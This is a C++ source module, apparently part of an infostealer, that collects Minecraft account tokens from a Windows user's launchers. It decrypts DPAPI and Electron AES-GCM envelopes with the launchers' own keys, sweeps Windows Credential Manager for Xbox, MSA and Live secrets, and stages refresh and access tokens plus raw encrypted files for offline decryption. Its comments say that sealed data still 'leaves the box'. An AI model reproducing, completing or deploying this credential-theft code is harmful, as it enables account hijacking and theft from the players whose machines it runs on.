#include "collector.hpp"
#include <wincred.h>  // WIN32_LEAN_AND_MEAN excludes CredEnumerateW

// ---------- Minecraft launchers / clients ----------
//
// One engine: specific extractors for launchers with published schemas,
// a generic JSON tree scan for everything else (Dawn, Modrinth, TLauncher,
// Laby, unknown launchers), Credential Manager for the vanilla MSA refresh
// token, DPAPI for launcher_msa_credentials.bin, raw capture for Badlion's
// encrypted .dat files. No network activity — validation is structural only.

namespace {

struct McAccount {
    std::string source, kind, name, uuid, expires, token;
};

std::vector<McAccount> g_accounts;
std::unordered_set<std::string> g_seen;

constexpr size_t MAX_TEXT = 4u * 1024u * 1024u;   // refuse to parse anything bigger
constexpr size_t MAX_SCAN_FILES = 800;            // cap per root walk

bool read_bounded(const fs::path& path, std::string& out) {
    std::error_code ec;
    if (!fs::is_regular_file(path, ec)) return false;
    uintmax_t size = fs::file_size(path, ec);
    if (ec || size == 0 || size > MAX_TEXT) {
        logmsg("minecraft/" + path.filename().string() + ": skipped (size)");
        return false;
    }
    std::ifstream f(path, std::ios::binary);
    if (!f) return false;
    out.assign(std::istreambuf_iterator<char>(f), std::istreambuf_iterator<char>());
    return true;
}

// JWT access tokens carry exp (unix seconds). Refresh tokens (MSA opaque
// strings) have none — expires stays "-".
std::string jwt_expiry(const std::string& token) {
    size_t a = token.find('.');
    size_t b = (a == std::string::npos) ? std::string::npos : token.find('.', a + 1);
    if (a == std::string::npos || b == std::string::npos) return "-";
    static const std::string b64abc =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string normalized;
    for (char c : token.substr(a + 1, b - a - 1))
        if (c != '=') normalized += (c == '-' ? b64abc[62] : c == '_' ? b64abc[63] : c);
    if (normalized.size() % 4) normalized.append(4 - normalized.size() % 4, '=');
    Bytes decoded = b64decode(normalized);
    std::string text(decoded.begin(), decoded.end());
    try {
        J j = parse_json_text(text);
        const J* exp = j.get("exp");
        if (!exp || exp->type != J::Num) return "-";
        time_t exp_time = (time_t)std::llround(std::stod(exp->s));
        struct tm tm_utc {};
        gmtime_s(&tm_utc, &exp_time);
        char buf[32]{};
        std::strftime(buf, sizeof(buf), "%Y-%m-%dT%H:%M:%SZ", &tm_utc);
        return buf;
    } catch (...) { return "-"; }
}

void add_account(const std::string& source, const std::string& kind,
                 const std::string& name, const std::string& uuid,
                 const std::string& token) {
    if (token.size() < 8) return;  // fail closed: empty/placeholder tokens skipped
    if (g_seen.count(token)) return;
    g_seen.insert(token);
    McAccount row;
    row.source = source;
    row.kind = kind;
    row.name = name.empty() ? "-" : name;
    row.uuid = uuid.empty() ? "-" : uuid;
    row.expires = jwt_expiry(token);
    row.token = token;
    g_accounts.push_back(row);
    logmsg("minecraft/" + source + ": +" + kind);
}

std::string sibling(const J& obj, std::initializer_list<const char*> keys) {
    for (const char* k : keys) {
        const J* v = obj.get(k);
        if (v && v->type == J::Str && !v->s.empty()) return v->s;
    }
    return "";
}

// Walk a parsed tree; every object holding a token-ish key yields accounts.
// Names/uuids come from siblings or a nested minecraftProfile object.
void scan_tree(const std::string& label, const J& j) {
    if (j.type == J::Obj) {
        const char* token_keys[] = {"refreshToken", "accessToken", "sessionToken", "token",
                                    "access_token", "msaOauthToken", "xboxLiveToken"};
        for (const char* key : token_keys) {
            const J* tok = j.get(key);
            if (!tok || tok->type != J::Str || tok->s.size() < 8) continue;
            std::string kind = (std::strcmp(key, "refreshToken") == 0) ? "refresh" : "access";
            std::string name = sibling(j, {"name", "username", "displayName", "ign"});
            std::string uuid = sibling(j, {"uuid", "id", "profileId"});
            const J* prof = j.get("minecraftProfile");
            if (prof && prof->type == J::Obj) {
                std::string pname = jstr(prof, "name");
                std::string pid = jstr(prof, "id");
                if (!pname.empty()) name = pname;
                if (!pid.empty()) uuid = pid;
            }
            add_account(label, kind, name, uuid, tok->s);
        }
        for (const auto& kv : j.obj) {
            (void)kv.first;
            if (kv.second.type == J::Obj || kv.second.type == J::Arr) scan_tree(label, kv.second);
        }
    } else if (j.type == J::Arr) {
        for (const auto& v : j.arr) scan_tree(label, v);
    }
}

bool scan_json_file(const std::string& label, const fs::path& path) {
    std::string text;
    if (!read_bounded(path, text)) return false;
    try { scan_tree(label, parse_json_text(text)); } catch (...) { return false; }
    return true;
}

// ---- secret unwrapping ----
//
// The launcher encrypts its token fields three different ways depending on
// version: plaintext, a DPAPI blob, or an Electron/Chromium "v10"/"v11"/"v20"
// envelope whose AES key sits DPAPI-wrapped in the launcher's Local State.
// All three are resolved here; anything else is handed back untouched so a
// plaintext token is never mangled by a failed decrypt.

bool has_prefix(const Bytes& raw, const char* tag, size_t n = 3) {
    return raw.size() >= n && std::memcmp(raw.data(), tag, n) == 0;
}

// DPAPI-wrapped AES key from an Electron profile's Local State
// (os_crypt.encrypted_key = base64("DPAPI" + blob)).
void load_launcher_key(const fs::path& profile_dir, Bytes& key) {
    if (!key.empty()) return;
    for (const fs::path& dir : {profile_dir, profile_dir.parent_path()}) {
        std::string text;
        if (!read_bounded(dir / "Local State", text)) continue;
        try {
            J j = parse_json_text(text);
            const J* oscrypt = j.get("os_crypt");
            if (!oscrypt) continue;
            std::string enc = jstr(oscrypt, "encrypted_key");
            if (enc.empty()) continue;
            Bytes raw = b64decode(enc);
            if (has_prefix(raw, "DPAPI", 5)) raw.erase(raw.begin(), raw.begin() + 5);
            Bytes plain = dpapi_unprotect(raw, {});
            if (plain.size() == 32) { key = plain; return; }
        } catch (...) {}
    }
}

// Decrypt a whole file/blob. Empty result means "could not".
std::string decrypt_blob_text(const Bytes& blob, const Bytes& key) {
    if (blob.size() < 16) return "";
    if ((has_prefix(blob, "v10") || has_prefix(blob, "v11") || has_prefix(blob, "v20")) && blob.size() > 15) {
        if (key.size() == 32) {
            Bytes plain = aes_gcm_decrypt(key, Bytes(blob.begin() + 3, blob.begin() + 15),
                                          Bytes(blob.begin() + 15, blob.end()), {});
            if (!plain.empty()) return std::string(plain.begin(), plain.end());
        }
        logmsg("minecraft/msa: v2x envelope, no matching key");
        return "";
    }
    Bytes plain = dpapi_unprotect(blob, {});
    if (!plain.empty()) return std::string(plain.begin(), plain.end());
    return "";
}

// Resolve one JSON token field: plaintext passes through, wrapped values are
// decrypted, and an undecryptable value returns empty so it is not stored as
// a fake token.
std::string resolve_secret(const std::string& value, const Bytes& key) {
    if (value.empty()) return "";
    if (value.rfind("eyJ", 0) == 0 || value.rfind("M.C", 0) == 0 ||
        value.rfind("M.", 0) == 0 || value.rfind("0.A", 0) == 0 ||
        value.rfind("Ew", 0) == 0)
        return value;
    Bytes raw = b64decode(value);
    if (raw.size() < 24) return value;
    if (has_prefix(raw, "v10") || has_prefix(raw, "v11") || has_prefix(raw, "v20")) {
        if (key.size() != 32) return "";
        Bytes plain = aes_gcm_decrypt(key, Bytes(raw.begin() + 3, raw.begin() + 15),
                                      Bytes(raw.begin() + 15, raw.end()), {});
        return std::string(plain.begin(), plain.end());
    }
    // DPAPI blob magic: 01 00 00 00 D0 8C 9D DF ...
    if (raw.size() > 100 && raw[0] == 0x01 && raw[1] == 0x00 && raw[2] == 0x00 &&
        raw[3] == 0x00) {
        Bytes plain = dpapi_unprotect(raw, {});
        return std::string(plain.begin(), plain.end());
    }
    return value;
}

// ---- specific extractors (published schemas) ----

// vanilla launcher_accounts.json / launcher_profiles_microsoft_store.json:
// { "accounts": { <localId>: { "accessToken": ..., "minecraftProfile": {id,name} } } }
// Newer launcher builds replace the plaintext tokens with DPAPI or Electron
// envelopes; both are unwrapped through the launcher's own Local State key.
void extract_vanilla(const std::string& label, const fs::path& path, const Bytes& key) {
    std::string text;
    if (!read_bounded(path, text)) return;
    J j;
    try {
        j = parse_json_text(text);
    } catch (...) {
        // whole file wrapped rather than the fields inside it
        std::string dec = decrypt_blob_text(Bytes(text.begin(), text.end()), key);
        if (dec.empty()) { logmsg("minecraft/" + label + ": parse failed"); return; }
        try { j = parse_json_text(dec); }
        catch (...) { logmsg("minecraft/" + label + ": parse failed"); return; }
    }
    try {
        const J* accounts = j.get("accounts");
        if (!accounts) { logmsg("minecraft/" + label + ": no accounts block"); return; }
        int found = 0;
        auto emit = [&](const J& acc) {
            std::string name, uuid;
            const J* prof = acc.get("minecraftProfile");
            if (prof && prof->type == J::Obj) { name = jstr(prof, "name"); uuid = jstr(prof, "id"); }
            if (name.empty()) name = jstr(&acc, "username");
            if (uuid.empty()) uuid = jstr(&acc, "uuid");
            struct { const char* field; const char* kind; } fields[] = {
                {"refreshToken", "refresh"}, {"msaRefreshToken", "refresh"},
                {"accessToken", "access"}, {"access_token", "access"},
            };
            for (const auto& f : fields) {
                std::string raw = jstr(&acc, f.field);
                if (raw.empty()) continue;
                std::string plain = resolve_secret(raw, key);
                if (plain.empty()) { logmsg("minecraft/" + label + ": " + f.field + " sealed"); continue; }
                add_account(label, f.kind, name, uuid, plain);
                ++found;
            }
        };
        if (accounts->type == J::Obj) {
            for (const auto& kv : accounts->obj) emit(kv.second);
        } else if (accounts->type == J::Arr) {
            for (const auto& acc : accounts->arr) emit(acc);
        }
        logmsg("minecraft/" + label + ": parsed (" + std::to_string(found) + ")");
    } catch (...) { logmsg("minecraft/" + label + ": parse failed"); }
}

// legacy launcher_profiles.json: { "authenticationDatabase": { <hash>:
//   { "accessToken": ..., "username": ..., "profiles": { <uuid>: <name> } } } }
void extract_vanilla_legacy(const std::string& label, const fs::path& path) {
    std::string text;
    if (!read_bounded(path, text)) return;
    try {
        J j = parse_json_text(text);
        const J* db = j.get("authenticationDatabase");
        if (!db || db->type != J::Obj) return;
        for (const auto& kv : db->obj) {
            const J* tok = kv.second.get("accessToken");
            if (!tok || tok->type != J::Str) continue;
            std::string name = jstr(&kv.second, "username");
            std::string uuid = kv.first;
            const J* profs = kv.second.get("profiles");
            if (profs && profs->type == J::Obj && !profs->obj.empty()) {
                uuid = profs->obj.begin()->first;
                // profiles maps uuid -> {displayName, ...}
                name = jstr(&profs->obj.begin()->second, "displayName");
            }
            add_account(label, "access", name, uuid, tok->s);
        }
        logmsg("minecraft/" + label + ": parsed");
    } catch (...) { logmsg("minecraft/" + label + ": parse failed"); }
}

// lunar accounts.json (schema published in CRIT-01): { "accounts": { <id>:
//   { "accessToken": JWT, "refreshToken": MSA, "minecraftProfile": {id,name} } } }
void extract_lunar(const std::string& label, const fs::path& path) {
    std::string text;
    if (!read_bounded(path, text)) return;
    try {
        J j = parse_json_text(text);
        const J* accounts = j.get("accounts");
        if (!accounts || accounts->type != J::Obj) return;
        for (const auto& kv : accounts->obj) {
            std::string name, uuid;
            const J* prof = kv.second.get("minecraftProfile");
            if (prof && prof->type == J::Obj) { name = jstr(prof, "name"); uuid = jstr(prof, "id"); }
            const J* refresh = kv.second.get("refreshToken");
            if (refresh && refresh->type == J::Str) add_account(label, "refresh", name, uuid, refresh->s);
            const J* access = kv.second.get("accessToken");
            if (access && access->type == J::Str) add_account(label, "access", name, uuid, access->s);
        }
        logmsg("minecraft/" + label + ": parsed");
    } catch (...) { logmsg("minecraft/" + label + ": parse failed"); }
}

// prism/polyMC/multimc accounts.json v3: { "accounts": [
//   { "ygg": { "token": ... }, "profile": {id,name}, "msaToken": { "token": ... } } ] }
void extract_prism(const std::string& label, const fs::path& path) {
    std::string text;
    if (!read_bounded(path, text)) return;
    try {
        J j = parse_json_text(text);
        const J* accounts = j.get("accounts");
        if (!accounts || accounts->type != J::Arr) return;
        for (const auto& acc : accounts->arr) {
            std::string name, uuid;
            const J* prof = acc.get("profile");
            if (prof && prof->type == J::Obj) { name = jstr(prof, "name"); uuid = jstr(prof, "id"); }
            const J* msa = acc.get("msaToken");
            if (msa && msa->type == J::Obj) {
                const J* mt = msa->get("token");
                if (mt && mt->type == J::Str) add_account(label, "refresh", name, uuid, mt->s);
            }
            const J* ygg = acc.get("ygg");
            if (ygg && ygg->type == J::Obj) {
                const J* yt = ygg->get("token");
                // "0" = offline account placeholder
                if (yt && yt->type == J::Str && yt->s != "0") add_account(label, "access", name, uuid, yt->s);
            }
        }
        logmsg("minecraft/" + label + ": parsed");
    } catch (...) { logmsg("minecraft/" + label + ": parse failed"); }
}

// Modrinth App 0.23+: auth moved from caches/metadata/minecraft_auth.json
// into app.db — minecraft_users (access + MSA refresh) and
// minecraft_device_tokens (device session proof).
void extract_modrinth_db(const fs::path& db_path) {
    try {
        std::error_code ec;
        if (!fs::is_regular_file(db_path, ec)) return;
        std::vector<std::vector<std::string>> rows;
        // missing minecraft_users must not abort the device sweep
        if (db_query(db_path, "SELECT uuid, username, access_token, refresh_token FROM minecraft_users", rows)) {
            for (const auto& row : rows) {
                if (row.size() < 4) continue;
                if (!row[3].empty()) add_account("modrinth", "refresh", row[1], row[0], row[3]);
                if (!row[2].empty()) add_account("modrinth", "access", row[1], row[0], row[2]);
            }
        } else {
            logmsg("minecraft/modrinth: minecraft_users unreadable");
        }
        std::vector<std::vector<std::string>> devices;
        if (db_query(db_path, "SELECT uuid, token FROM minecraft_device_tokens", devices))
            for (const auto& row : devices) {
                if (row.size() < 2 || row[1].empty()) continue;
                add_account("modrinth", "device", "-", row[0], row[1]);
            }
        logmsg("minecraft/modrinth: app.db parsed");
    } catch (...) { logmsg("minecraft/modrinth: failed"); }
}

// GDLauncher: account tokens live in gdl_conf.db (sqlite). Table names move
// between versions — enumerate and dump any account/token table.
void extract_gdlauncher(const fs::path& db_path) {
    try {
        std::error_code ec;
        if (!fs::is_regular_file(db_path, ec)) return;
        std::vector<std::vector<std::string>> tables;
        if (!db_query(db_path, "SELECT name FROM sqlite_master WHERE type='table'", tables)) {
            logmsg("minecraft/gdlauncher: db open failed");
            return;
        }
        for (const auto& t : tables) {
            if (t.empty()) continue;
            std::string table = lower(t[0]);
            if (table.find("account") == std::string::npos &&
                table.find("token") == std::string::npos)
                continue;
            std::string quoted = table;
            for (size_t i = quoted.find('"'); i != std::string::npos; i = quoted.find('"', i + 2))
                quoted.insert(i, 1, '"');  // double quotes to survive exotic names
            std::vector<std::vector<std::string>> rows;
            if (!db_query(db_path, "SELECT * FROM \"" + quoted + "\" LIMIT 200", rows)) continue;
            for (const auto& row : rows)
                for (const auto& cell : row) {
                    // cells bypass read_bounded — gate them here
                    if (cell.size() < 8 || cell.size() > MAX_TEXT) continue;
                    if (cell.find('{') == std::string::npos) continue;
                    try { scan_tree("gdlauncher", parse_json_text(cell)); } catch (...) {}
                }
        }
    } catch (...) { logmsg("minecraft/gdlauncher: failed"); }
    logmsg("minecraft/gdlauncher: db scanned");
}

// vanilla MSA credential blob — plain DPAPI on old builds, Chromium
// os_crypt envelope ("v10"/"v20") on the current Electron launcher
void extract_msa_blob(const std::string& label, const fs::path& path, const Bytes& key) {
    std::string raw;
    if (!read_bounded(path, raw)) return;
    std::string text = decrypt_blob_text(Bytes(raw.begin(), raw.end()), key);
    if (text.empty()) { logmsg("minecraft/" + label + ": sealed blob"); return; }
    try {
        scan_tree(label, parse_json_text(text));
    } catch (...) {
        // bare token, not JSON — reject binary noise before storing
        bool clean = text.size() >= 8;
        for (char c : text)
            if ((unsigned char)c < 0x20 && c != '\t' && c != '\r' && c != '\n') { clean = false; break; }
        if (clean) add_account(label, "refresh", "-", "-", text);
        else logmsg("minecraft/" + label + ": unrecognised blob");
    }
}

// Windows Credential Manager — the vanilla launcher keeps its Xbox Live creds
// under XBoxLive/MicrosoftAccount targets. Runs as the user, so enumeration
// succeeds. Blobs are usually UTF-16LE, so widen before scanning for tokens.
void extract_credman(const fs::path& stage) {
    std::vector<std::string> dump;
    try {
        DWORD count = 0;
        PCREDENTIALW* creds = nullptr;
        if (!CredEnumerateW(nullptr, 0, &count, &creds)) {
            logmsg("minecraft/credman: enumerate failed");
            return;
        }
    for (DWORD i = 0; i < count; ++i) {
        std::string name = wstr_to_utf8(creds[i]->TargetName ? creds[i]->TargetName : L"");
        std::string low = lower(name);
        if (low.find("xbl") == std::string::npos && low.find("xbox") == std::string::npos &&
            low.find("minecraft") == std::string::npos && low.find("live") == std::string::npos &&
            low.find("msa") == std::string::npos)
            continue;
        if (!creds[i]->CredentialBlob || creds[i]->CredentialBlobSize == 0 ||
            creds[i]->CredentialBlobSize > MAX_TEXT)
            continue;
        std::string text(reinterpret_cast<const char*>(creds[i]->CredentialBlob),
                         creds[i]->CredentialBlobSize);
        // UTF-16LE blob: flatten so token hunting sees readable text
        std::string flat = text;
        if (text.find('\0') != std::string::npos) {
            std::wstring wide(text.size() / 2, L'\0');
            std::memcpy(wide.data(), text.data(), (text.size() / 2) * sizeof(wchar_t));
            flat = wstr_to_utf8(wide);
        }
        std::string label = "credman-" + name.substr(0, 40);
        // back off lead/continuation bytes so the cut never splits UTF-8
        while (!label.empty() && (unsigned char)label.back() >= 0x80 &&
               (unsigned char)label.back() < 0xC0)
            label.pop_back();
        if (label == "credman-") label = "credman";
        bool scanned = false;
        try { scan_tree(label, parse_json_text(flat)); scanned = true; } catch (...) {}
        if (!scanned) {
            // binary-ish blob: hoover JWT-shaped substrings
            size_t pos = 0;
            while ((pos = flat.find("eyJ", pos)) != std::string::npos) {
                size_t end = pos;
                while (end < flat.size() && (std::isalnum((unsigned char)flat[end]) ||
                       flat[end] == '-' || flat[end] == '_' || flat[end] == '.'))
                    ++end;
                add_account(label, "access", "-", "-", flat.substr(pos, end - pos));
                pos = end;
            }
        }
        // keep the sealed blob too — Xbox tokens are binary, not JWTs
        if (dump.size() < 64)
            dump.push_back(name + " = " + b64encode(Bytes(text.begin(), text.end())));
    }
    CredFree(creds);
    logmsg("minecraft/credman: swept");
    } catch (...) { logmsg("minecraft/credman: failed"); }
    if (!dump.empty())
        write_json_lines(stage / "extra" / "minecraft" / "credman.json", dump);
}

// Badlion stores accounts in encrypted binary DBs — no public decryptor.
// Capture raw; decryption is a phase-2 problem.
void capture_badlion(const fs::path& stage) {
    try {
        fs::path roots[] = {ROAM / "Badlion Client", LOCAL / "Badlion Client"};
        const char* files[] = {"accounts.dat", "launcher_blc_xbox_mapping.dat", "login_cache.dat"};
        for (const auto& root : roots) {
            std::error_code ec;
            if (!fs::is_directory(root, ec)) continue;
            // per-root subdir: two roots writing the same filenames overwrite
            fs::path out = stage / "extra" / "minecraft" / "badlion" / root.filename().string();
            fs::create_directories(out, ec);
            int captured = 0;
            for (const char* name : files) {
                fs::path src = root / name;
                std::string data;
                if (!read_bounded(src, data)) continue;
                std::ofstream f(out / name, std::ios::binary);
                f.write(data.data(), (std::streamsize)data.size());
                f.close();
                if (f) ++captured;
            }
            logmsg("minecraft/badlion: " + std::to_string(captured) + " dat files captured (encrypted)");
        }
    } catch (...) { logmsg("minecraft/badlion: failed"); }
}

// fallback sweep: any launcher, any version — if it wrote a token in JSON, it's read
void sweep_roots() {
    fs::path roots[] = {
        ROAM / ".dawn", LOCAL / ".dawn",                      // Dawn (ex-Feather)
        ROAM / "ModrinthApp", ROAM / "com.modrinth.theseus",  // Modrinth App
        ROAM / "PrismLauncher", ROAM / "PolyMC", ROAM / "MultiMC", ROAM / "ATLauncher",  // MultiMC family
        ROAM / ".lunarclient", HOME / ".lunarclient",         // Lunar extras
        ROAM / ".minecraft",                                  // TLauncher + vanilla extras
        ROAM / ".tlauncher",                                  // TLauncher starter data
        ROAM / ".hmcl", HOME / ".hmcl",                        // HMCL
        ROAM / "gdlauncher_carbon", ROAM / "gdlauncher_plus",  // GDLauncher generations
        ROAM / "LabyMod Launcher", ROAM / "LabyMod", LOCAL / "LabyMod",  // Laby
        ROAM / ".feather",                                    // pre-rename installs
    };
    const char* skip[] = {"cache", "caches", "logs", "assets", "versions", "libraries", "profiles",
                          "meta", "downloads", "mods", "config", "saves", "launcher_logs",
                          "java_versions", "natives", "webcache", "store", "backup"};
    auto skip_dir = [&skip](const std::string& name) {
        std::string n = lower(name);
        for (const char* s : skip) if (n == s) return true;
        return false;
    };
    for (const auto& root : roots) {
        std::error_code ec;
        if (!fs::is_directory(root, ec)) continue;
        std::string label = root.filename().string();
        if (!label.empty() && label[0] == '.') label.erase(0, 1);  // ".dawn" -> "dawn"
        if (label.empty()) label = "sweep";
        size_t seen_files = 0;
        // skip_permission_denied: one locked dir must not truncate the walk
        for (fs::recursive_directory_iterator it(
                 root, fs::directory_options::skip_permission_denied, ec),
             end;
             it != end && !ec; it.increment(ec)) {
            if (seen_files > MAX_SCAN_FILES) {
                logmsg("minecraft/sweep: file cap hit at " + label);
                break;
            }
            std::error_code ec2;
            if (it->is_directory(ec2)) {
                // prune whole subtrees — descending into meta/libraries wastes
                // the enumeration, not just the file filter
                if (skip_dir(it->path().filename().string())) it.disable_recursion_pending();
                continue;
            }
            if (!it->is_regular_file(ec2)) continue;
            ++seen_files;
            const fs::path& p = it->path();
            std::string ext = lower(p.extension().string());
            if (ext != ".json" && ext != ".txt") continue;
            // lexical only — fs::relative() would stat-walk per file
            std::string rel = p.lexically_relative(root).generic_string();
            bool pruned = false;
            size_t start = 0;
            while (start <= rel.size()) {
                size_t slash = rel.find('/', start);
                std::string part = rel.substr(start, (slash == std::string::npos) ? std::string::npos : slash - start);
                if (skip_dir(part)) { pruned = true; break; }
                if (slash == std::string::npos) break;
                start = slash + 1;
            }
            if (pruned) continue;
            if (!scan_json_file(label, p))
                logmsg("minecraft/sweep: unreadable " + p.string());
        }
    }
}

// ---- vanilla launcher roots ----
//
// Three install flavours, and a machine can have all of them at once:
//   %APPDATA%\.minecraft                                        standalone launcher
//   %LOCALAPPDATA%\Packages\<pkg>\LocalCache\{Roaming,Local}\.minecraft   Store/Xbox build
//   %APPDATA%\Minecraft Launcher, %LOCALAPPDATA%\MinecraftLauncher        Electron shell
struct VanillaRoot { std::string label; fs::path dir; };

std::vector<VanillaRoot> vanilla_roots() {
    std::vector<VanillaRoot> roots;
    std::error_code ec;
    auto push = [&roots](const std::string& label, const fs::path& dir) {
        std::error_code e;
        if (!fs::is_directory(dir, e)) return;
        for (const auto& r : roots) if (r.dir == dir) return;
        roots.push_back({label, dir});
    };
    push("vanilla", ROAM / ".minecraft");
    for (fs::directory_iterator it(
             LOCAL / "Packages", fs::directory_options::skip_permission_denied, ec), end;
         it != end && !ec; it.increment(ec)) {
        std::error_code e;
        if (!it->is_directory(e)) continue;
        std::string pkg = lower(it->path().filename().string());
        // release, beta and preview ship under different package families
        if (pkg.find("minecraft") == std::string::npos &&
            pkg.find("mojang") == std::string::npos &&
            pkg.find("4297127d64ec6") == std::string::npos)
            continue;
        push("vanilla-store", it->path() / "LocalCache" / "Roaming" / ".minecraft");
        push("vanilla-store", it->path() / "LocalCache" / "Local" / ".minecraft");
        push("vanilla-store", it->path() / "LocalState" / ".minecraft");
    }
    push("launcher", ROAM / "Minecraft Launcher");
    push("launcher", LOCAL / "MinecraftLauncher");
    push("launcher", LOCAL / "Minecraft Launcher");
    return roots;
}

// Whatever stays sealed still leaves the box verbatim — decryptable offline.
void capture_vanilla_raw(const fs::path& stage, const std::string& label, const fs::path& dir) {
    std::error_code ec;
    const char* files[] = {"launcher_accounts.json", "launcher_accounts_microsoft_store.json",
                           "launcher_profiles.json", "launcher_profiles_microsoft_store.json",
                           "launcher_msa_credentials.bin", "launcher_msa_credentials.json",
                           "launcher_entitlements.json", "launcher_product_state.json"};
    fs::path out = stage / "extra" / "minecraft" / "vanilla" / label;
    for (const char* name : files) {
        fs::path src = dir / name;
        if (!fs::is_regular_file(src, ec)) continue;
        fs::create_directories(out, ec);
        if (!copy_live(src, out / name))
            logmsg("minecraft/vanilla: copy failed " + std::string(name));
    }
}

}  // namespace

int write_minecraft_accounts(const fs::path& stage) {
    std::stable_sort(g_accounts.begin(), g_accounts.end(), [](const McAccount& a, const McAccount& b) {
        const std::string* a_cols[] = {&a.source, &a.kind, &a.name, &a.uuid, &a.expires, &a.token};
        const std::string* b_cols[] = {&b.source, &b.kind, &b.name, &b.uuid, &b.expires, &b.token};
        for (size_t i = 0; i < 6; ++i) {
            int cmp = natural_cmp(*a_cols[i], *b_cols[i]);
            if (cmp != 0) return cmp < 0;
        }
        return false;
    });
    const std::vector<std::string> headers = {"source", "kind", "name", "uuid", "expires", "token"};
    std::string payload = "{\r\n  \"count\": " + std::to_string(g_accounts.size()) +
                          ",\r\n  \"accounts\": [";
    if (!g_accounts.empty()) {
        payload += "\r\n";
        for (size_t i = 0; i < g_accounts.size(); ++i) {
            payload += "    {\r\n";
            std::string values[] = {g_accounts[i].source, g_accounts[i].kind, g_accounts[i].name,
                                    g_accounts[i].uuid, g_accounts[i].expires, g_accounts[i].token};
            for (size_t h = 0; h < headers.size(); ++h) {
                payload += std::string(6, ' ') + json_string(headers[h]) + ": " +
                           json_string(safe_text(values[h]));
                if (h + 1 < headers.size()) payload += ",";
                payload += "\r\n";
            }
            payload += "    }";
            if (i + 1 < g_accounts.size()) payload += ",";
            payload += "\r\n";
        }
    }
    payload += "  ]\r\n}\r\n";
    write_json_file(stage / "minecraft.json", payload);
    logmsg("minecraft accounts: " + std::to_string(g_accounts.size()));
    return (int)g_accounts.size();
}

void collect_minecraft(const fs::path& stage) {
    // every launcher flavour, every token envelope — misses are logged
    for (const auto& root : vanilla_roots()) {
        Bytes key;
        load_launcher_key(root.dir, key);
        logmsg("minecraft/" + root.label + ": " + root.dir.string() +
               (key.empty() ? " (no os_crypt key)" : " (os_crypt key)"));
        extract_vanilla(root.label, root.dir / "launcher_accounts.json", key);
        extract_vanilla(root.label, root.dir / "launcher_accounts_microsoft_store.json", key);
        extract_vanilla(root.label, root.dir / "launcher_profiles_microsoft_store.json", key);
        extract_vanilla_legacy(root.label + "-legacy", root.dir / "launcher_profiles.json");
        extract_msa_blob(root.label + "-msa", root.dir / "launcher_msa_credentials.bin", key);
        extract_msa_blob(root.label + "-msa-json", root.dir / "launcher_msa_credentials.json", key);
        capture_vanilla_raw(stage, root.label, root.dir);
    }
    // Lunar keeps its data directly under the user profile (%USERPROFILE%),
    // not %APPDATA% - both are checked because forks and older builds differ.
    for (const auto& base : {HOME, ROAM}) {
        extract_lunar("lunar", base / ".lunarclient" / "settings" / "game" / "accounts.json");
        extract_lunar("lunar-backup", base / ".lunarclient" / "settings" / "game-backup" / "accounts.json");
    }
    extract_prism("prism", ROAM / "PrismLauncher" / "accounts.json");
    extract_prism("polymc", ROAM / "PolyMC" / "accounts.json");
    extract_prism("multimc", ROAM / "MultiMC" / "accounts.json");
    extract_prism("atlauncher", ROAM / "ATLauncher" / "accounts.json");
    scan_json_file("hmcl", ROAM / ".hmcl" / "accounts.json");
    scan_json_file("hmcl", HOME / ".hmcl" / "accounts.json");
    scan_json_file("tlauncher", ROAM / ".minecraft" / "TlauncherProfiles.json");
    scan_json_file("modrinth", ROAM / "ModrinthApp" / "caches" / "metadata" / "minecraft_auth.json");
    extract_modrinth_db(ROAM / "ModrinthApp" / "app.db");
    extract_gdlauncher(ROAM / "gdlauncher_carbon" / "data" / "gdl_conf.db");
    extract_credman(stage);
    capture_badlion(stage);
    sweep_roots();
}
